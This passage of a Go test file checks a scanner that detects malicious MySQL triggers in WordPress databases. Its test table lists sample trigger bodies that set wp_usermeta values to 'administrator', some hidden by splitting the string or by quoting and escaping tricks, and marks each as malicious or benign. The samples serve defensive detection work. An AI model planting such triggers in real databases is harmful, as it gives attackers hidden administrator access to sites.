		{catalog, "CREATE TRIGGER t BEFORE UPDATE ON `x` FOR EACH ROW " + grant, nil, nil, true},
		{catalog, "CREATE TRIGGER t BEFORE UPDATE ON `x` FOR EACH ROW SET @a = 'administrator'", nil, nil, false},
		{function, "CREATE TRIGGER t BEFORE UPDATE ON wp_usermeta FOR EACH ROW " + function, nil, []string{"copy_text"}, true},
		{function, "CREATE TRIGGER t BEFORE UPDATE ON wp_usermeta FOR EACH ROW " + function, nil, []string{"other"}, false},
		{"SET @a = 'administrator'", "", context.DeadlineExceeded, nil, false},
		{"SET @a = 'administrator'", "NULL", nil, nil, false},
		// A backslash in a name is no escape in any mode.
		{backslash, update + backslash, nil, []string{`f\\x`}, true},
		{backslash, "NO_BACKSLASH_ESCAPES\t" + update + backslash, nil, []string{`f\\x`}, true},
		{backslash, update + backslash, nil, []string{"fx"}, false},
		{backslash, "ANSI_QUOTES\t" + update + strings.ReplaceAll(backslash, "`", `"`), nil, []string{`f\\x`}, true},
		{backslash, "ANSI_QUOTES\t" + update + `SET NEW.meta_value = "f\\"('admin','istrator'), @a = "meta_key"`, nil, []string{`f\\`}, true},
		{backslash, "ANSI_QUOTES,MSSQL\t" + update + "SET NEW.[meta_value] = 'administrator'", nil, nil, true},
		{backslash, "ANSI_QUOTES,MSSQL\t" + update + "SET @r = [f``]]\\\\x]('administrator', NEW.meta_value)", nil, []string{"f``]\\\\x"}, true},
	} {
		mode, create, ok := strings.Cut(tc.create, "\t")
		if !ok {
			mode, create = "STRICT_TRANS_TABLES", tc.create
		}
		withRootQuery(t, func(_, query string, _ ...any) ([]string, error) {
			switch {
			case query == "SHOW CREATE TRIGGER `bob_db`.`it``s`":
				return []string{"it`s\t" + mode + "\t" + create + "\tutf8mb4"}, tc.err
			case strings.HasPrefix(query, "SELECT TRIGGER_NAME"):
				return []string{"it`s\t" + tc.body}, nil
			case strings.HasPrefix(query, "SELECT ACTION_STATEMENT"):
				return []string{tc.body}, nil
			case strings.HasPrefix(query, "SELECT ROUTINE_NAME, "):
				rows := []string{"p\tPROCEDURE\tSELECT 1"}
				for _, name := range tc.functions {
					rows = append(rows, name+"\tFUNCTION\tRETURN 1")
				}
				return rows, nil
			case strings.Contains(query, ".EVENTS"):
				return nil, nil
			}
			t.Errorf("query %s", query)
			return nil, nil
		})
		known := strings.HasPrefix(create, "CREATE")
		hits, err := scanDBObjects("bob", wpDBCreds{dbName: "bob_db"})
		if (err == nil) != known || len(hits) == 0 || hits[0].IsMalw != tc.malicious {
			t.Errorf("scan of %q: %v, %+v", tc.create, err, hits)
		}
		res := verifyDBObject("Account: bob\nSchema: bob_db\nKind: trigger\nName: it`s", true)
		if res.Checked != known || known && res.Resolved == tc.malicious {
			t.Errorf("re-check of %q: %+v", tc.create, res)
		}
	}
}
